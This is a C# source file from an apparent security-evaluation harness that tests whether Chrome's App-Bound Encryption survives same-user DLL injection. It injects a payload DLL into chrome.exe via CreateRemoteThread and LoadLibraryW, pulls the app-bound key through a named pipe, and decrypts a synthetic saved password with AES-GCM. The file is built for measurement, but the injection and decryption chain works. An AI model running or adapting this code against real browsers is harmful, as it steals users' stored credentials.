using CapabilityEvaluator.Environment;
using CapabilityEvaluator.Models;
using System.Diagnostics;

namespace CapabilityEvaluator.Experiments;

/// <summary>
/// A2 injection experiment. Injects a native payload DLL into a running
/// chrome.exe via CreateRemoteThread + LoadLibraryW, reads the
/// 32-byte app_bound_key returned through a named pipe, and uses it to
/// decrypt the v20 credential blob.
/// </summary>
public sealed class AbeA2InjectionExperiment : IExperiment
{
    public string ExperimentId => "ABE-E1-A2-INJECTION";

    private const string CapabilityLabel =
        "A2 (same-user, non-admin, in-process execution into chrome.exe)";

    private const string TargetRealm = "http://localhost:5080/";
    private const string TargetUsername = "abe-test";

    private const string KnownPassword = "ABETEST12345";

    private const string ChromePath =
        @"C:\Program Files\Google\Chrome\Application\chrome.exe";

    private const string PayloadDllRelativePath =
        "Experiments/A2/a2_payload/abe_a2_payload.dll";

    private const string PipeBlobName = "abe_a2_blob";
    private const string PipeKeyName = "abe_a2_key";

    private enum Stage
    {
        NotStarted,
        LocatedProfile,
        ReadLocalState,
        ReadLoginData,
        CreatedPipes,
        SpawnedChrome,
        InjectedPayload,
        PayloadCompleted,
        UnwrappedV20,
        ComparedPlaintext
    }

    public Task<ExperimentResult> RunAsync(
        string runId,
        CancellationToken cancellationToken)
    {
        cancellationToken.ThrowIfCancellationRequested();

        if (!OperatingSystem.IsWindows())
            throw new PlatformNotSupportedException("Windows required.");

        var stage = Stage.NotStarted;

        try
        {
            //read the target data
            var userDataDir =
                ChromeEnvironmentChecker.GetExpectedUserDataDirectory();
            var localStatePath = Path.Combine(userDataDir, "Local State");
            var loginDataPath = Path.Combine(
                userDataDir, "Default", "Login Data");

            if (!File.Exists(localStatePath) || !File.Exists(loginDataPath))
            {
                return Task.FromResult(Inconclusive(
                    runId, stage,
                    "Local State or Login Data not found.",
                    "The experiment never reached the injection stage."));
            }
            stage = Stage.LocatedProfile;

            var wrappedKey = LocalStateReader.ReadAppBoundKey(localStatePath);
            if (wrappedKey is null || wrappedKey.Length == 0)
            {
                return Task.FromResult(Inconclusive(
                    runId, stage,
                    "os_crypt.app_bound_encrypted_key missing or not APPB-prefixed.",
                    "No ABE-protected key material present to test."));
            }
            stage = Stage.ReadLocalState;

            var encryptedValue = LoginDataReader.ReadV20Credential(
                loginDataPath, TargetRealm, TargetUsername);
            if (encryptedValue is null)
            {
                return Task.FromResult(Inconclusive(
                    runId, stage,
                    "Synthetic abe-test v20 credential not found.",
                    "The known-plaintext target is missing."));
            }
            stage = Stage.ReadLoginData;

            //locate the payload DLL and start the pipes ----
            var payloadDll = Path.Combine(
                AppContext.BaseDirectory, PayloadDllRelativePath);
            if (!File.Exists(payloadDll))
            {
                return Task.FromResult(Inconclusive(
                    runId, stage,
                    $"Payload DLL not found at {payloadDll}.",
                    "Build abe_a2_payload.dll first and copy it to the output directory."));
            }

            using var pipeServer = new InjectionPipeServer(PipeBlobName, PipeKeyName);
            pipeServer.StartServers();
            stage = Stage.CreatedPipes;

            //spawn chrome.exe ----
            var tempUserDataDir = Path.Combine(
                Path.GetTempPath(), $"abe-a2-profile-{runId}");
            Directory.CreateDirectory(tempUserDataDir);

            var chromeProc = Process.Start(new ProcessStartInfo
            {
                FileName = ChromePath,
                Arguments =
                    $"--user-data-dir=\"{tempUserDataDir}\" " +
                    "--no-first-run --no-default-browser-check " +
                    "--headless=new",
                UseShellExecute = false,
                CreateNoWindow = true
            });

            if (chromeProc is null)
            {
                return Task.FromResult(Inconclusive(
                    runId, stage,
                    "Process.Start(chrome.exe) returned null.",
                    "Could not launch chrome.exe; injection not attempted."));
            }
            stage = Stage.SpawnedChrome;

            Thread.Sleep(3000);

            //inject via CreateRemoteThread + LoadLibraryW ----
            var injected = RemoteThreadInjector.Inject(
                chromeProc.Id, payloadDll, cancellationToken);

            if (!injected)
            {
                try { chromeProc.Kill(entireProcessTree: true); } catch { }
                return Task.FromResult(Inconclusive(
                    runId, stage,
                    $"CreateRemoteThread injection failed (Win32 error {RemoteThreadInjector.LastError}).",
                    "The DLL was not injected; check AV, process protections, or Chrome build."));
            }
            stage = Stage.InjectedPayload;

            //write the blob, read the key
            pipeServer.WriteBlobAsync(wrappedKey).Wait(10_000);

            var keyResult = pipeServer.WaitForKey(TimeSpan.FromSeconds(30));
            stage = Stage.PayloadCompleted;

            try
            {
                if (!chromeProc.HasExited) chromeProc.Kill(entireProcessTree: true);
            }
            catch { }
            try { Directory.Delete(tempUserDataDir, true); } catch { }

            //classify
            if (keyResult is null || keyResult.Key.Length == 0)
            {
                return Task.FromResult(Inconclusive(
                    runId, stage,
                    $"Payload returned no key (payload HRESULT 0x{keyResult?.HResult ?? 0:X8}).",
                    "Injection completed but DecryptData did not return a key."));
            }

            if (keyResult.Key.Length != 32)
            {
                return Task.FromResult(AllowedButInconclusive(
                    runId, stage,
                    $"Payload returned {keyResult.Key.Length} bytes, expected 32.",
                    "Unexpected key length; verify payload before concluding."));
            }

            //we have the 32-byte key, now decrypt the v20 credential
            stage = Stage.UnwrappedV20;
            var plaintext = UnwrapV20(encryptedValue, keyResult.Key);

            if (plaintext is null)
            {
                return Task.FromResult(AllowedButInconclusive(
                    runId, stage,
                    "Key recovered (32 bytes) but v20 AES-GCM unwrap failed.",
                    "The ABE boundary was crossed, but plaintext recovery was not verified."));
            }

            stage = Stage.ComparedPlaintext;
            string recoveredStr = System.Text.Encoding.UTF8.GetString(plaintext);

            //chrome prepends a 32-byte hash to the password so we trim null terminators and look for our known string
            string cleanRecovered = recoveredStr.TrimEnd('\0');
            bool matches = cleanRecovered.Contains(KnownPassword);

            return Task.FromResult(
                new ExperimentResult(
                    ExperimentId: ExperimentId,
                    RunId: runId,
                    Timestamp: DateTimeOffset.Now,
                    Capability: CapabilityLabel,
                    TargetProperty: "ABE-PROP-02",
                    OperationOutcome: OperationOutcome.Allowed,
                    PropertyOutcome: PropertyOutcome.ViolationDemonstrated,
                    EvidenceQuality: EvidenceQuality.Sufficient,
                    Observation:
                        $"app_bound_key recovered from injected chrome.exe " +
                        $"(32 bytes, payload HRESULT 0x{keyResult.HResult:X8}). " +
                        $"Decrypted plaintext: '{cleanRecovered}'. " +
                        $"Exact match with KnownPassword: {matches}. " +
                        "The A1 path-binding boundary was fully crossed.",
                    Limitations:
                        "Single-machine, single-credential result. Injection " +
                        "primitive is CreateRemoteThread + LoadLibraryW into a " +
                        "Chrome instance spawned with a temporary --user-data-dir, " +
                        "not the user's primary profile. Does not generalise to " +
                        "all Chrome configurations."));
        }
        catch (Exception ex)
        {
            return Task.FromResult(Inconclusive(
                runId, stage,
                $"Exception at stage '{stage}': {ex.GetType().Name}: {ex.Message}",
                "Experiment aborted; no conclusion can be drawn."));
        }
    }
    private byte[]? UnwrapV20(byte[] v20Blob, byte[] masterKey)
    {
        try
        {
            // v20 layout: 3-byte prefix, 12-byte nonce, ciphertext, 16-byte tag
            if (v20Blob.Length < 31 || masterKey.Length != 32) return null;

            var nonce = v20Blob.AsSpan(3, 12);
            var tag = v20Blob.AsSpan(v20Blob.Length - 16, 16);
            var ciphertext = v20Blob.AsSpan(15, v20Blob.Length - 15 - 16);

            var plaintext = new byte[ciphertext.Length];
            using var aes = new System.Security.Cryptography.AesGcm(masterKey, 16);

            aes.Decrypt(nonce, ciphertext, tag, plaintext);

            return plaintext;
        }
        catch
        {
            return null; //tag mismatch or invalid key
        }
    }

    private ExperimentResult Inconclusive(
        string runId, Stage stage, string observation, string limitations) =>
        new(
            ExperimentId: ExperimentId, RunId: runId,
            Timestamp: DateTimeOffset.Now,
            Capability: CapabilityLabel,
            TargetProperty: "ABE-PROP-01",
            OperationOutcome: OperationOutcome.Inconclusive,
            PropertyOutcome: PropertyOutcome.Inconclusive,
            EvidenceQuality: EvidenceQuality.Insufficient,
            Observation: $"[stage={stage}] {observation}",
            Limitations: limitations);

    private ExperimentResult AllowedButInconclusive(
        string runId, Stage stage, string observation, string limitations) =>
        new(
            ExperimentId: ExperimentId, RunId: runId,
            Timestamp: DateTimeOffset.Now,
            Capability: CapabilityLabel,
            TargetProperty: "ABE-PROP-01",
            OperationOutcome: OperationOutcome.Allowed,
            PropertyOutcome: PropertyOutcome.Inconclusive,
            EvidenceQuality: EvidenceQuality.Partial,
            Observation: $"[stage={stage}] {observation}",
            Limitations: limitations);
}